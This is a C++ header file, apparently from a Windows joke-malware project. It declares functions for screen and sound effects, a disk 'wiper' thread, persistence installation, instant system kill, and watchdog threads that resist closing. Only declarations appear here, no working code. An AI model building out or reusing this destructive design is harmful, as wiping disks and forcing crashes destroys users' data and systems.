// Enable XP styles
#pragma comment(linker,"\"/manifestdependency:type='win32' \
name='Microsoft.Windows.Common-Controls' version='6.0.0.0' \
processorArchitecture='*' publicKeyToken='6595b64144ccf1df' language='*'\"")

#pragma once

#include <Windows.h>
#include <TlHelp32.h>
#include <Shlwapi.h>
#include <Shlobj.h>
#include <Psapi.h>
#include <magnification.h>
#include <wincrypt.h>

#pragma comment(lib, "Shlwapi.lib")
#pragma comment(lib, "Shell32.lib")
#pragma comment(lib, "Psapi.lib")
#pragma comment(lib, "Magnification.lib")
#pragma comment(lib, "Advapi32.lib")
#pragma comment(lib, "Ole32.lib")
#pragma comment(lib, "Winmm.lib")
#pragma comment(lib, "User32.lib")
#pragma comment(lib, "Gdi32.lib")

#include "data.h"
#include "payloads.h"

int random();
void strReverseW(LPWSTR str);

HANDLE open(LPWSTR path, LPWSTR args);
HANDLE open(LPWSTR path, LPWSTR args, LPWSTR dir);
LPWSTR renameFile(LPWSTR originalName, LPWSTR newName);

PAYLOADHOST(payloadHostDefault);

LRESULT CALLBACK WindowProcWatchdog(HWND hwnd, UINT uMsg, WPARAM wParam, LPARAM lParam);
LRESULT CALLBACK WindowProcNoClose(HWND hwnd, UINT uMsg, WPARAM wParam, LPARAM lParam);

void kill();
void killWindowsInstant();

DWORD WINAPI watchdogThread(LPVOID);

BOOL CALLBACK CleanWindowsProc(HWND hwnd, LPARAM lParam);

PAYLOADFUNCTIONDEFAULT(payloadExecute);
PAYLOADFUNCTIONDEFAULT(payloadMoveCursor);

PAYLOADHOST(payloadCrazyBus);
PAYLOADHOST(playSoundHost);

LRESULT CALLBACK messageBoxHookMove(int, WPARAM, LPARAM);

PAYLOADFUNCTIONDEFAULT(payloadJoelSounds);

PAYLOADHOST(payloadBonzi);
BOOL CALLBACK hideProc(HWND hwnd, LPARAM lParam);
BOOL CALLBACK hideProc2(HWND hwnd, LPARAM lParam);
LRESULT CALLBACK WindowProcBonzi(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam);
DWORD WINAPI bonziWatchdogThread(LPVOID parameter);

PAYLOADHOST(payloadAnimation);
DWORD WINAPI animationThread(LPVOID parameter);

PAYLOADHOST(payloadChangeCursor);
PAYLOADHOST(payloadChangeDesktop);
PAYLOADHOST(payloadTree);

PAYLOADHOST(payloadChangeColors);
PAYLOADHOST(payloadWiper);
void randomJunk(LPBYTE buffer, DWORD size);
DWORD WINAPI wiperThread(LPVOID parameter);
void installPersistence();

DWORD WINAPI messageThread(LPVOID parameter);
LRESULT CALLBACK messageBoxHookButton(int, WPARAM, LPARAM);

MCIERROR playSound(LPWSTR alias, BOOL async);
MCIERROR playSound(LPWSTR alias, LPWSTR type, LPWSTR path, BOOL async);
MCIERROR playSound(LPWSTR alias, LPWSTR path, BOOL async);
MCIERROR openSound(LPWSTR path, LPWSTR alias, LPWSTR type);
MCIERROR stopSound(LPWSTR alias);

void memSet(VOID *ptr, char value, int count);
float sin(float x);

DWORD getParentProcess(DWORD pid);